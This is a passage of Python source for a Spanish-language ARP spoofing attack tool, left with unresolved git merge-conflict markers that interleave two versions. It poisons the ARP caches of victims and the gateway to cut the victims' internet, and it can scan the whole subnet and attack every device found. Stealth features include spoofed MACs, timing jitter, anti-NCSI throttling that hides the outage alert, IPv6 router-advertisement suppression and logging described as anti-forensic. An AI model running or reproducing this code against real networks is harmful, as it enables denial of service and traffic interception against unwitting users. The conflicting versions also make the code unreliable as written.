        write_callback("» Resolviendo objetivo...\n")
        info = _resolver_objetivo(objetivo)
        if not info or not info["ip"] or not info["mac"]:
            modo_txt = {"ip": "IP", "mac": "MAC", "host": "hostname"}.get(
                info["modo"] if info else None, "objetivo")
            write_callback(f"✗ No se pudo resolver el {modo_txt} '{objetivo}'.\n")
<<<<<<< HEAD
            self.logger.log(f"[ARP] Error: sin resolución para {objetivo}", "err")
            self._restore_ip_forwarding(write_callback)
            if self._is_current_session(session_id):
                stop_callback()
            return

        # 5. Resolver MAC real del gateway
        mac_gw_real = _obtener_mac(gateway)

        # 6. Blindaje ARP Local del Usuario (ARP Pinning Nativo)
        iface_for_pinning = win_index or win_name
        if pinning and mac_gw_real:
            self._activar_blindaje_arp(iface_for_pinning, gateway, mac_gw_real, write_callback)

        # 7. Verificación pasiva previa de defensas de red (DAI / 802.1Q)
        entorno_gestionado = self._verificar_defensas_red(active_iface, gateway, write_callback)

        # Estado compartido
=======
            if info and info["modo"] == "mac":
                write_callback("  Pipeline: caché ARP → unicast → scan L2\n"
                               "  La MAC no respondió en ninguna fase.\n"
                               "  ¿Dispositivo apagado, fuera de rango o\n"
                               "  con aleatorización MAC activa?\n")
            elif info and info["modo"] == "host":
                write_callback("  Protocolos: mDNS + NetBIOS + LLMNR (paralelo)\n"
                               "  No respondió a ningún protocolo.\n"
                               "  ¿Nombre correcto? ¿Misma subred?\n")
            else:
                write_callback("  ¿Npcap? ¿IP activa?\n")
            self.logger.log(f"[ARP] Error: sin resolución para {objetivo}", "err")
            self._restore_ip_forwarding(write_callback)
            stop_callback()
            return

        # Guardar MAC real del gateway ANTES de empezar (para el monitor)
        mac_gw_real = _obtener_mac(gateway)

        # Estado compartido (hilo de envío + monitor + seguimiento)
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
        fab = info.get("fabricante", _fabricante_mac(info["mac"]))
        estado = {
            "objetivo": objetivo,
            "modo": info["modo"],
            "ip": info["ip"],
            "mac": info["mac"],
            "fabricante": fab,
<<<<<<< HEAD
            "online": True,
            "cambios_ip": 0,
            "ultimo_cambio": 0.0,
            "mac_gw_real": mac_gw_real,
=======
            "online": True,            # Visibilidad actual del objetivo
            "cambios_ip": 0,           # Contador de cambios de IP detectados
            "ultimo_cambio": 0.0,      # Timestamp del último cambio
            "mac_gw_real": mac_gw_real,  # MAC legítima del gateway
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
        }
        lock = threading.Lock()

        modos_txt = {
            "ip": "IP fija",
            "mac": f"MAC de hardware → {fab} (seguimiento L2)",
<<<<<<< HEAD
            "host": "Hostname (mDNS / NetBIOS / LLMNR)",
        }
        write_callback(f"» Objeto:    {objetivo}  [{modos_txt[estado['modo']]}]\n")
        write_callback(f"» Target:    {estado['ip']}  ({estado['mac']})\n")
        if fab != "Desconocido" and fab != "—":
            write_callback(f"» Vendor:    {fab}\n")
        write_callback(f"» Gateway:   {gateway}  ({mac_gw_real or '?'})\n")
        write_callback(f"» Interfaz:  {win_name or active_iface} (enlace estricto)\n")
        write_callback(f"» MAC spoof: {mac_src}  [{modo_mac_txt}]\n")
        write_callback(f"» Vector:    DUAL-VECTOR (op=1 + op=2) + Monitor Bidireccional\n")
        if pasivo:
            write_callback(f"» Modo:      100% PASIVO / REACTIVO (Cero huella de tráfico continuo)\n")
        if ncsi_evasion:
            write_callback(f"» Evasión:   THROTTLING ANTI-NCSI (Evita alerta 'Sin Internet' en la víctima)\n")
        if ipv6_kill:
            write_callback(f"» IPv6:      SUPRESIÓN ACTIVA (ICMPv6 RA Lifetime=0)\n")
        if garp:
            write_callback(f"» GARP:      DIRIGIDO UNICAST (cada {_GARP_CADA} ciclos — sin alertar router)\n")
        write_callback("─" * 48 + "\n")
        self.logger.log(f"[ARP] Iniciado Dual-Vector → {objetivo} ({estado['ip']})", "warn")

        # Registrar sesión activa para rescate y restauración limpia de emergencia
        session_tracker = _ActiveARPSession(
            self, [(estado["ip"], estado["mac"])], gateway, mac_gw_real,
            active_iface, iface_for_pinning
        )
        _register_active_session(session_tracker)

        try:
=======
            "host": f"Hostname (mDNS / NetBIOS / LLMNR)",
        }
        write_callback(f"» Objeto:  {objetivo}  [{modos_txt[estado['modo']]}]\n")
        write_callback(f"» Target:  {estado['ip']}  ({estado['mac']})\n")
        if fab != "Desconocido" and fab != "—":
            write_callback(f"» Vendor:  {fab}\n")
        write_callback(f"» Gateway: {gateway}  ({mac_gw_real or '?'})\n")
        write_callback(f"» MAC src: {mac_src}  [evasión OUI: {oui}]\n")
        if seguimiento and estado["modo"] != "ip":
            write_callback(f"» Seguimiento dinámico: adaptativo ({_INTERVALO_MIN}-{_INTERVALO_MAX}s)\n")
            if estado["modo"] == "mac":
                write_callback(f"  Pipeline: caché ARP → unicast → scan L2\n")
            else:
                write_callback(f"  Protocolos: mDNS + NetBIOS + LLMNR (paralelo)\n")
        write_callback(f"» Modo: BIDIRECCIONAL — víctima + gateway envenenados\n")
        write_callback(f"» IP Forwarding: desactivado (sin reenvío de tráfico)\n")
        if garp:
            write_callback(f"» GARP: activado — broadcast cada {_GARP_CADA} pkts\n")
        write_callback(f"» Resultado: víctima SIN internet TOTAL / tú CON internet\n")
        write_callback("─" * 48 + "\n")
        self.logger.log(f"[ARP] Iniciado BIDIRECCIONAL → {objetivo} ({estado['ip']})", "warn")

        try:
            # ── Paquete ARP víctima: le dice que el gateway está en mac_src
            # La víctima envía todo su tráfico a nosotros → lo descartamos
            def _construir_pkt_victima(ip_dst, mac_dst):
                return (Ether(src=mac_src, dst=mac_dst) /
                        ARP(pdst=ip_dst, hwdst=mac_dst,
                            psrc=gateway, hwsrc=mac_src, op=2))

            # ── Paquete ARP gateway: le dice que la víctima está en mac_src
            # El gateway envía respuestas a nosotros → las descartamos
            def _construir_pkt_gateway(ip_victima, mac_gw):
                if not mac_gw:
                    return None
                return (Ether(src=mac_src, dst=mac_gw) /
                        ARP(pdst=gateway, hwdst=mac_gw,
                            psrc=ip_victima, hwsrc=mac_src, op=2))

>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
            # ── Seguimiento dinámico (IPs cambiantes) ──────────────────
            if seguimiento and estado["modo"] != "ip":
                threading.Thread(
                    target=self._seguimiento_loop,
<<<<<<< HEAD
                    args=(estado, lock, gateway, mac_src, active_iface, ipv6_kill, write_callback, stop_event),
                    daemon=True
                ).start()

                threading.Thread(
                    target=self._dhcp_watcher,
                    args=(estado, lock, gateway, mac_src, active_iface, ipv6_kill, write_callback, stop_event),
                    daemon=True
                ).start()

            # ── Monitor reactivo bidireccional (intercepta op=1 y op=2) ─
            threading.Thread(
                target=self._arp_monitor,
                args=(estado, lock, gateway, mac_src, active_iface, ipv6_kill, write_callback, stop_event),
                daemon=True
            ).start()

            # ── INYECCIÓN INICIAL BIDIRECCIONAL ──
            ip_act, mac_act = estado["ip"], estado["mac"]
            write_callback("  ⚡ Inyección inicial Dual-Vector (víctima + gateway)...\n")
            for i in range(4):
                if stop_event.is_set() or not _estado["arp"].is_set():
                    break
                batch = []
                pkts_v = self._pkts_envenenar_victima(ip_act, mac_act, gateway, mac_src)
                if pkts_v:
                    batch.extend(pkts_v)
                if mac_gw_real:
                    pkts_g = self._pkts_envenenar_gateway(ip_act, mac_gw_real, gateway, mac_src)
                    if pkts_g:
                        batch.extend(pkts_g)
                if ipv6_kill and i == 0:
                    pkt_ra = self._pkt_suprimir_ipv6(mac_act, mac_src)
                    if pkt_ra:
                        batch.append(pkt_ra)
                if batch:
                    sendp(batch, iface=active_iface, verbose=0)
                if i < 3 and stop_event.wait(timeout=0.08):
                    break
            if not stop_event.is_set() and _estado["arp"].is_set():
                write_callback("  ✔ Caché ARP y rutas IPv6 configuradas — corte activo\n")

            # ── Bucle de envío periódico / reactivo ────────────────────
            n = 0
            while not stop_event.is_set() and _estado["arp"].is_set():
=======
                    args=(estado, lock, gateway, mac_src, write_callback),
                    daemon=True
                ).start()

                # ── DHCP Sniffer pasivo (complementa al polling) ───────
                threading.Thread(
                    target=self._dhcp_watcher,
                    args=(estado, lock, gateway, mac_src, write_callback),
                    daemon=True
                ).start()

            # ── Monitor reactivo ARP BIDIRECCIONAL ────────────────────
            threading.Thread(
                target=self._arp_monitor,
                args=(estado, lock, gateway, mac_src, write_callback),
                daemon=True
            ).start()

            # ── RÁFAGA INICIAL — envenenar rápido ─────────────────────
            # Enviar 8 paquetes seguidos en AMBAS direcciones para
            # asegurar que la caché ARP de víctima Y gateway se
            # envenenen ANTES de que puedan comunicarse.
            ip_act, mac_act = estado["ip"], estado["mac"]
            write_callback("  ⚡ Ráfaga inicial BIDIRECCIONAL (8×2 pkts)...\n")
            for _ in range(8):
                # Envenenar víctima
                sendp(_construir_pkt_victima(ip_act, mac_act), verbose=0)
                # Envenenar gateway
                pkt_gw = _construir_pkt_gateway(ip_act, mac_gw_real)
                if pkt_gw:
                    sendp(pkt_gw, verbose=0)
                time.sleep(0.04)  # 40ms entre cada par
            write_callback("  ✔ Caché ARP envenenada (víctima + gateway)\n")

            # ── Bucle de envío ARP BIDIRECCIONAL ──────────────────────
            n = 8  # Ya enviamos 8 pares en la ráfaga
            while _estado["arp"].is_set():
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
                with lock:
                    ip_act, mac_act = estado["ip"], estado["mac"]
                    online = estado["online"]
                    current_mac_gw = estado["mac_gw_real"]

                if not online:
<<<<<<< HEAD
                    if current_mac_gw:
                        pkts_g = self._pkts_envenenar_gateway(ip_act, current_mac_gw, gateway, mac_src)
                        if pkts_g:
                            sendp(pkts_g, iface=active_iface, verbose=0)
                    if stop_event.wait(timeout=5):
                        break
                    continue

                if pasivo:
                    # En modo puramente reactivo, el monitor ARP responde a op=1 y op=2.
                    # Se mantiene solo un latido lento cada 30s para refresco de caché.
                    if stop_event.wait(timeout=1.0):
                        break
                    n += 1
                    if n % 30 == 0:
                        pkts_v = self._pkts_envenenar_victima(ip_act, mac_act, gateway, mac_src)
                        if pkts_v:
                            sendp(pkts_v, iface=active_iface, verbose=0)
                    continue

                # Evasión NCSI / Throttling:
                if ncsi_evasion and (n % 4 == 0):
                    if stop_event.wait(timeout=1.0):
                        break
                    n += 1
                    continue

                # Inyección periódica Dual-Vector en lote (víctima + gateway + IPv6)
                batch = []
                pkts_v = self._pkts_envenenar_victima(ip_act, mac_act, gateway, mac_src)
                if pkts_v:
                    batch.extend(pkts_v)
                if current_mac_gw:
                    pkts_g = self._pkts_envenenar_gateway(ip_act, current_mac_gw, gateway, mac_src)
                    if pkts_g:
                        batch.extend(pkts_g)
                if ipv6_kill and n % 3 == 0:
                    pkt_ra = self._pkt_suprimir_ipv6(mac_act, mac_src)
                    if pkt_ra:
                        batch.append(pkt_ra)
                if batch:
                    sendp(batch, iface=active_iface, verbose=0)

                n += 1
                write_callback(f"  ↗ ciclo #{n:4d} → {ip_act} (Dual-Vector ↔ Bidireccional)\n")
                # Log solo cada 10 ciclos y sin incluir la IP destino (anti-forense)
                if n % 10 == 0:
                    self.logger.log(f"[ARP] ciclo #{n} activo", "pkt")

                # GARP Unicast Dirigido (solo si no hay switch gestionado con DAI activo)
                if garp and not entorno_gestionado and n % _GARP_CADA == 0:
                    self._enviar_garp(gateway, mac_src, [mac_act], active_iface, write_callback)

                # Verificar efectividad mediante unicast directo
                if n % _VERIFICAR_CADA == 0:
                    ok = self._verificar_efectividad_unicast(ip_act, mac_act, active_iface)
                    if ok:
                        write_callback("  ✔ Víctima activa — conexión interceptada\n")
                    else:
                        write_callback("  ⚠ Víctima no responde — ¿desconectada o dormida?\n")

                # Respeta el intervalo configurado por el usuario con jitter/Poisson
                base = max(0.5, float(interval_base or 3))
                if stealth:
                    iv = _intervalo_poisson(base, min_val=max(0.5, base * 0.5), max_val=max(2.0, base * 1.6))
                elif jitter:
                    iv = max(0.5, base + random.uniform(-base * 0.15, base * 0.15))
                else:
                    iv = max(0.5, base + random.uniform(-base * 0.10, base * 0.10))
                if stop_event.wait(timeout=iv):
                    break
=======
                    # Objetivo offline: no enviar paquetes, solo esperar
                    # Pero seguimos envenenando al gateway para que si
                    # la víctima vuelve, no tenga una ventana de internet
                    if current_mac_gw:
                        pkt_gw = _construir_pkt_gateway(ip_act, current_mac_gw)
                        if pkt_gw:
                            sendp(pkt_gw, verbose=0)
                    time.sleep(2)
                    continue

                # Envenenar víctima
                sendp(_construir_pkt_victima(ip_act, mac_act), verbose=0)
                # Envenenar gateway
                pkt_gw = _construir_pkt_gateway(ip_act, current_mac_gw)
                if pkt_gw:
                    sendp(pkt_gw, verbose=0)

                n += 1
                write_callback(f"  ↗ pkt #{n:4d} → {ip_act} (↔ bidireccional)\n")
                self.logger.log(f"[ARP] #{n} pkts → {ip_act} (bidireccional)", "pkt")

                # ── Gratuitous ARP periódico ──────────────────────────
                if garp and n % _GARP_CADA == 0:
                    self._enviar_garp(gateway, mac_src, write_callback)

                # ── Verificar efectividad ─────────────────────────────
                # Usamos unicast directo en vez de broadcast, para no
                # provocar que el gateway responda con su MAC real
                if n % _VERIFICAR_CADA == 0:
                    ok = self._verificar_efectividad_unicast(
                        ip_act, mac_act
                    )
                    if ok:
                        write_callback("  ✔ Víctima activa — internet cortado\n")
                    else:
                        write_callback("  ⚠ Víctima no responde — ¿desconectada?\n")

                # Intervalo con jitter
                if stealth:
                    iv = random.uniform(interval_base * 0.6, interval_base * 1.8)
                elif jitter:
                    iv = interval_base + random.uniform(-0.5, 0.5)
                else:
                    iv = interval_base
                time.sleep(max(0.5, iv))
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe

        except Exception as e:
            write_callback(f"✗ Error: {e}\n")
            self.logger.log(f"[ARP] Error: {e}", "err")
        finally:
<<<<<<< HEAD
            _unregister_active_session(session_tracker)
            with lock:
                ip_final, mac_final = estado["ip"], estado["mac"]
                mac_gw_final = estado.get("mac_gw_real") or mac_gw_real
            # Restaurar tablas ARP a la legitimidad
            self._restore_arp(ip_final, gateway, mac_final, mac_gw_final, active_iface, write_callback)
            # Restaurar IP Forwarding nativo
            self._restore_ip_forwarding(write_callback)
            # Desactivar Blindaje ARP Local nativo
            self._desactivar_blindaje_arp(write_callback)

=======
            with lock:
                ip_final, mac_final = estado["ip"], estado["mac"]
            self._restore_arp(ip_final, gateway, mac_final, mac_gw_real, write_callback)
            # Restaurar IP forwarding
            self._restore_ip_forwarding(write_callback)
            # Resumen de la sesión
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
            with lock:
                cambios = estado["cambios_ip"]
            if cambios > 0:
                write_callback(f"📊 Cambios de IP detectados durante la sesión: {cambios}\n")
<<<<<<< HEAD
            if self._is_current_session(session_id):
                stop_callback()

    # ── Loop Multi-Target ─────────────────────────────────────────────
    def _multi_arp_loop(self, targets_list, gateway, interval_base,
                        stealth, jitter, oui, write_callback,
                        stop_callback, garp=False, ipv6_kill=True, pinning=True,
                        pasivo=False, ncsi_evasion=False,
                        session_id=None, stop_event=None, prev_thread=None):
        """Loop de ataque ARP multi-target con Burst Smoothing y evasión avanzada."""
        stop_event = stop_event or threading.Event()
        if not self._wait_previous_worker(prev_thread, stop_event, write_callback):
            return

        try:
            from scapy.all import sendp, conf
        except ImportError:
            return

        # 1. Enlace estricto de interfaz
        scapy_iface, win_name, win_index, _, _ = self._get_active_iface_info(gateway)
        active_iface = scapy_iface or conf.iface
        conf.iface = active_iface

        # 2. Desactivar IP forwarding nativo
        self._disable_ip_forwarding(write_callback)

        # 3. MAC de ataque (Blackhole Dinámico LAA)
        mac_src, modo_mac_txt = self._resolver_mac_src(oui, active_iface)

        # 4. MAC real del gateway
        mac_gw_real = _obtener_mac(gateway)

        # 5. Blindaje ARP Local nativo
        iface_for_pinning = win_index or win_name
        if pinning and mac_gw_real:
            self._activar_blindaje_arp(iface_for_pinning, gateway, mac_gw_real, write_callback)

        # 6. Verificación pasiva previa de defensas de red
        entorno_gestionado = self._verificar_defensas_red(active_iface, gateway, write_callback)

        write_callback("» Modo multi-target BIDIRECCIONAL activado\n")
        write_callback("─" * 48 + "\n")

        # 7. Descubrir targets
        targets = {}

        if targets_list == "*":
=======
            stop_callback()

    # ── Loop multi-target ────────────────────────────────────────────
    def _multi_arp_loop(self, targets_list, gateway, interval_base,
                        stealth, jitter, oui, write_callback,
                        stop_callback, garp=False):
        """Loop de ataque ARP a múltiples objetivos (round-robin).

        Técnica BIDIRECCIONAL aplicada a N víctimas simultáneamente.
        Si targets_list es "*", escanea la subred y ataca a todos los
        dispositivos encontrados (excluyendo gateway y propia IP).
        """
        try:
            from scapy.all import Ether, ARP, sendp
        except ImportError:
            return

        # Desactivar IP forwarding para corte total
        self._disable_ip_forwarding(write_callback)

        # MAC de ataque — SIEMPRE explícita, nunca None
        if oui != "ninguno":
            mac_src = _mac_aleatoria(oui)
        else:
            try:
                from scapy.all import get_if_hwaddr, conf
                mac_src = get_if_hwaddr(conf.iface)
            except Exception:
                mac_src = _mac_propia()

        # MAC real del gateway (para el monitor reactivo)
        mac_gw_real = _obtener_mac(gateway)

        write_callback("» Modo multi-target BIDIRECCIONAL activado\n")
        write_callback("─" * 48 + "\n")

        # ── Descubrir targets ─────────────────────────────────────────
        targets = {}  # {ip: {"mac": ..., "fabricante": ..., "online": True}}

        if targets_list == "*":
            # Escanear toda la subred
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
            write_callback("» Escaneando subred para descubrir dispositivos...\n")
            from modulos.discovery import _subred_local
            rango = _subred_local()
            dispositivos = _scan_rango(rango, timeout=4)

            ip_local = _cfg.IP_LOCAL
            for ip, mac in dispositivos:
<<<<<<< HEAD
                if ip == gateway or ip == ip_local or not _is_unicast_mac(mac):
=======
                if ip == gateway or ip == ip_local:
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
                    continue
                fab = _fabricante_mac(mac)
                targets[ip] = {
                    "mac": mac,
                    "fabricante": fab,
                    "online": True,
                }

            if not targets:
                write_callback("✗ No se encontraron dispositivos en la subred.\n")
                self.logger.log("[ARP Multi] Sin dispositivos.", "err")
                self._restore_ip_forwarding(write_callback)
<<<<<<< HEAD
                self._desactivar_blindaje_arp(write_callback)
                if self._is_current_session(session_id):
                    stop_callback()
                return
        else:
=======
                stop_callback()
                return
        else:
            # Lista manual de objetivos
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
            for obj in targets_list:
                obj = obj.strip()
                if not obj:
                    continue
                write_callback(f"» Resolviendo '{obj}'...\n")
                info = _resolver_objetivo(obj)
<<<<<<< HEAD
                if info and info["ip"] and info["mac"] and _is_unicast_mac(info["mac"]):
=======
                if info and info["ip"] and info["mac"]:
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
                    fab = info.get("fabricante", _fabricante_mac(info["mac"]))
                    targets[info["ip"]] = {
                        "mac": info["mac"],
                        "fabricante": fab,
                        "online": True,
                    }
                    write_callback(f"  ✔ {info['ip']} ({info['mac']}) — {fab}\n")
                else:
<<<<<<< HEAD
                    write_callback(f"  ✗ No se pudo resolver o MAC no válida: '{obj}'\n")
=======
                    write_callback(f"  ✗ No se pudo resolver '{obj}'\n")
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe

            if not targets:
                write_callback("✗ Ningún objetivo pudo resolverse.\n")
                self.logger.log("[ARP Multi] Sin objetivos válidos.", "err")
                self._restore_ip_forwarding(write_callback)
<<<<<<< HEAD
                self._desactivar_blindaje_arp(write_callback)
                if self._is_current_session(session_id):
                    stop_callback()
                return

=======
                stop_callback()
                return

        # ── Mostrar resumen ───────────────────────────────────────────
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
        lock = threading.Lock()
        write_callback("─" * 48 + "\n")
        write_callback(f"» Atacando {len(targets)} dispositivo(s):\n")
        for ip, info in targets.items():
            fab = info["fabricante"]
            fab_txt = f" — {fab}" if fab != "Desconocido" else ""
            write_callback(f"  • {ip}  ({info['mac']}){fab_txt}\n")
<<<<<<< HEAD
        write_callback(f"» Gateway:   {gateway}  ({mac_gw_real or '?'})\n")
        write_callback(f"» Interfaz:  {win_name or active_iface} (enlace estricto)\n")
        write_callback(f"» MAC spoof: {mac_src}  [{modo_mac_txt}]\n")
        write_callback(f"» Vector:    DUAL-VECTOR (op=1 + op=2) + Monitor Bidireccional\n")
        if pasivo:
            write_callback(f"» Modo:      100% PASIVO / REACTIVO (Cero huella periódica)\n")
        if ncsi_evasion:
            write_callback(f"» Evasión:   THROTTLING ANTI-NCSI (Evita alerta 'Sin Internet')\n")
        write_callback("─" * 48 + "\n")
        self.logger.log(f"[ARP Multi] Iniciado Dual-Vector → {len(targets)} víctimas", "warn")

        # Registrar sesión activa multi-target
        session_tracker = _ActiveARPSession(
            self, [(ip, info["mac"]) for ip, info in targets.items()],
            gateway, mac_gw_real, active_iface, iface_for_pinning
        )
        _register_active_session(session_tracker)

        # Monitor reactivo multi-target
        threading.Thread(
            target=self._arp_monitor_multi,
            args=(targets, lock, gateway, mac_src, mac_gw_real,
                  active_iface, ipv6_kill, write_callback, stop_event),
=======
        write_callback(f"» Gateway: {gateway}  ({mac_gw_real or '?'})\n")
        write_callback(f"» MAC src: {mac_src}  [OUI: {oui}]\n")
        write_callback(f"» Modo: BIDIRECCIONAL round-robin (corte total)\n")
        write_callback(f"» IP Forwarding: desactivado\n")
        if garp:
            write_callback(f"» GARP: activado — broadcast cada {_GARP_CADA} ciclos\n")
        write_callback(f"» Resultado: víctimas SIN internet TOTAL / tú CON internet\n")
        write_callback("─" * 48 + "\n")
        self.logger.log(
            f"[ARP Multi] Iniciado BIDIRECCIONAL → {len(targets)} víctimas", "warn"
        )

        # ── Monitor reactivo multi-target BIDIRECCIONAL ───────────────
        threading.Thread(
            target=self._arp_monitor_multi,
            args=(targets, lock, gateway, mac_src, mac_gw_real,
                  write_callback),
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
            daemon=True
        ).start()

        try:
<<<<<<< HEAD
            # ── INYECCIÓN INICIAL MULTI-TARGET ──
            write_callback(f"  ⚡ Inyección inicial Dual-Vector ({len(targets)} objetivos)...\n")
            for burst in range(3):
                if stop_event.is_set() or not _estado["arp"].is_set():
                    break
                batch = []
                for ip, info in targets.items():
                    pkts_v = self._pkts_envenenar_victima(ip, info["mac"], gateway, mac_src)
                    if pkts_v:
                        batch.extend(pkts_v)
                    if mac_gw_real:
                        pkts_g = self._pkts_envenenar_gateway(ip, mac_gw_real, gateway, mac_src)
                        if pkts_g:
                            batch.extend(pkts_g)
                    if ipv6_kill and burst == 0:
                        pkt_ra = self._pkt_suprimir_ipv6(info["mac"], mac_src)
                        if pkt_ra:
                            batch.append(pkt_ra)
                if batch:
                    sendp(batch, iface=active_iface, verbose=0)
                if burst < 2 and stop_event.wait(timeout=0.12):
                    break
            if not stop_event.is_set() and _estado["arp"].is_set():
                write_callback("  ✔ Objetivos configurados — corte activo\n")

            ciclo = 0
            n_pkts = len(targets) * 4 * 3
            while not stop_event.is_set() and _estado["arp"].is_set():
=======
            # ── Ráfaga inicial multi-target BIDIRECCIONAL ─────────────
            write_callback(f"  ⚡ Ráfaga inicial ({len(targets)} × 8×2 pkts)...\n")
            for ip, info in targets.items():
                for _ in range(8):
                    # Envenenar víctima
                    pkt_v = (Ether(src=mac_src, dst=info["mac"]) /
                             ARP(pdst=ip, hwdst=info["mac"],
                                 psrc=gateway, hwsrc=mac_src, op=2))
                    sendp(pkt_v, verbose=0)
                    # Envenenar gateway
                    if mac_gw_real:
                        pkt_g = (Ether(src=mac_src, dst=mac_gw_real) /
                                 ARP(pdst=gateway, hwdst=mac_gw_real,
                                     psrc=ip, hwsrc=mac_src, op=2))
                        sendp(pkt_g, verbose=0)
                    time.sleep(0.025)
            write_callback("  ✔ Cachés ARP envenenadas (víctimas + gateway)\n")

            n = len(targets) * 8  # Paquetes de la ráfaga
            ciclo = 0
            while _estado["arp"].is_set():
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
                ciclo += 1

                with lock:
                    ips_activos = [
                        (ip, info) for ip, info in targets.items()
                        if info["online"]
                    ]

                if not ips_activos:
<<<<<<< HEAD
                    if stop_event.wait(timeout=5):
                        break
                    continue

                if pasivo:
                    if stop_event.wait(timeout=1.0):
                        break
                    continue

                # Evasión NCSI / Throttling en multi-target
                if ncsi_evasion and (ciclo % 4 == 0):
                    if stop_event.wait(timeout=1.0):
                        break
                    continue

                batch = []
                for ip, info in ips_activos:
                    pkts_v = self._pkts_envenenar_victima(ip, info["mac"], gateway, mac_src)
                    if pkts_v:
                        batch.extend(pkts_v)
                    if mac_gw_real:
                        pkts_g = self._pkts_envenenar_gateway(ip, mac_gw_real, gateway, mac_src)
                        if pkts_g:
                            batch.extend(pkts_g)
                    if ipv6_kill and ciclo % 3 == 0:
                        pkt_ra = self._pkt_suprimir_ipv6(info["mac"], mac_src)
                        if pkt_ra:
                            batch.append(pkt_ra)
                if batch:
                    sendp(batch, iface=active_iface, verbose=0)
                    n_pkts += len(batch)

                write_callback(
                    f"  ↗ ciclo #{ciclo:4d} → {len(ips_activos)} víctimas "
                    f"({n_pkts} pkts total) Dual-Vector\n"
                )
                self.logger.log(f"[ARP Multi] ciclo #{ciclo} → {len(ips_activos)} víctimas", "pkt")

                # GARP Unicast Dirigido (solo si no hay switch gestionado con DAI activo)
                if garp and not entorno_gestionado and ciclo % _GARP_CADA == 0:
                    active_macs = [info["mac"] for _, info in ips_activos]
                    self._enviar_garp(gateway, mac_src, active_macs, active_iface, write_callback)

                # Muestra de verificación
                if ciclo % _VERIFICAR_CADA == 0 and ips_activos:
                    muestra = random.choice(ips_activos)
                    ok = self._verificar_efectividad_unicast(muestra[0], muestra[1]["mac"], active_iface)
                    if ok:
                        write_callback(f"  ✔ {muestra[0]} activa — conexión cortada\n")

                base = max(0.5, float(interval_base or 3))
                if stealth:
                    iv = _intervalo_poisson(base, min_val=max(0.5, base * 0.5), max_val=max(2.0, base * 1.6))
                elif jitter:
                    iv = max(0.5, base + random.uniform(-base * 0.15, base * 0.15))
                else:
                    iv = max(0.5, base + random.uniform(-base * 0.10, base * 0.10))
                if stop_event.wait(timeout=iv):
                    break
=======
                    # Aún así, seguir envenenando el gateway para
                    # todas las IPs por si las víctimas vuelven
                    if mac_gw_real:
                        with lock:
                            for ip, info in targets.items():
                                pkt_g = (Ether(src=mac_src, dst=mac_gw_real) /
                                         ARP(pdst=gateway, hwdst=mac_gw_real,
                                             psrc=ip, hwsrc=mac_src, op=2))
                                sendp(pkt_g, verbose=0)
                    time.sleep(2)
                    continue

                # Round-robin BIDIRECCIONAL: envenenar víctima + gateway
                for ip, info in ips_activos:
                    # Envenenar víctima
                    pkt_v = (Ether(src=mac_src, dst=info["mac"]) /
                             ARP(pdst=ip, hwdst=info["mac"],
                                 psrc=gateway, hwsrc=mac_src, op=2))
                    sendp(pkt_v, verbose=0)
                    # Envenenar gateway
                    if mac_gw_real:
                        pkt_g = (Ether(src=mac_src, dst=mac_gw_real) /
                                 ARP(pdst=gateway, hwdst=mac_gw_real,
                                     psrc=ip, hwsrc=mac_src, op=2))
                        sendp(pkt_g, verbose=0)
                    n += 1

                write_callback(
                    f"  ↗ ciclo #{ciclo:4d} → {len(ips_activos)} víctimas "
                    f"({n} pkts total) ↔ bidireccional\n"
                )
                self.logger.log(
                    f"[ARP Multi] ciclo #{ciclo} → {len(ips_activos)} víctimas",
                    "pkt"
                )

                # ── GARP periódico (más eficiente para multi-target) ──
                if garp and ciclo % _GARP_CADA == 0:
                    self._enviar_garp(gateway, mac_src, write_callback)

                # ── Verificar efectividad (muestra aleatoria) ─────────
                if ciclo % _VERIFICAR_CADA == 0 and ips_activos:
                    muestra = random.choice(ips_activos)
                    ok = self._verificar_efectividad(muestra[0])
                    if ok:
                        write_callback(
                            f"  ✔ {muestra[0]} activa — internet cortado\n"
                        )
                    else:
                        write_callback(
                            f"  ⚠ {muestra[0]} no responde — ¿desconectada?\n"
                        )

                # Intervalo
                if stealth:
                    iv = random.uniform(interval_base * 0.6, interval_base * 1.8)
                elif jitter:
                    iv = interval_base + random.uniform(-0.5, 0.5)
                else:
                    iv = interval_base
                time.sleep(max(0.5, iv))
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe

        except Exception as e:
            write_callback(f"✗ Error: {e}\n")
            self.logger.log(f"[ARP Multi] Error: {e}", "err")
        finally:
<<<<<<< HEAD
            _unregister_active_session(session_tracker)
            write_callback(f"⟳ Restaurando ARP de {len(targets)} víctima(s) + gateway...\n")
            for ip, info in targets.items():
                self._restore_arp(ip, gateway, info["mac"], mac_gw_real, active_iface, write_callback)
            write_callback("✔ Tablas ARP restauradas legítimamente.\n")
            self._restore_ip_forwarding(write_callback)
            self._desactivar_blindaje_arp(write_callback)
            if self._is_current_session(session_id):
                stop_callback()

    # ── Monitor ARP Reactivo (Single-Target) ──────────────────────────
    def _arp_monitor(self, estado, lock, gateway, mac_src, active_iface, ipv6_kill,
                     write_callback, stop_event=None):
        """Monitorea tráfico ARP bidireccional (op=1 y op=2) y re-envenena al instante.

        Contrarresta las 4 condiciones reales de recuperación de caché ARP:
          1. Víctima pregunta por el gateway (op=1) → envenenar víctima (+ gateway)
          2. Gateway real responde con su MAC legítima (op=2) → re-envenenar víctima (+ gateway)
          3. Gateway pregunta por la víctima (op=1) → envenenar gateway (+ víctima)
          4. Víctima responde al gateway con su MAC real (op=2) → re-envenenar gateway
        """
        try:
            from scapy.all import sniff, ARP, Ether, sendp
        except ImportError:
            return

        stop_event = stop_event or threading.Event()
        mac_src_norm = mac_src.lower().replace("-", ":")

        def _responder(pkt):
            if stop_event.is_set() or not _estado["arp"].is_set():
                return
            try:
                if not pkt.haslayer(ARP):
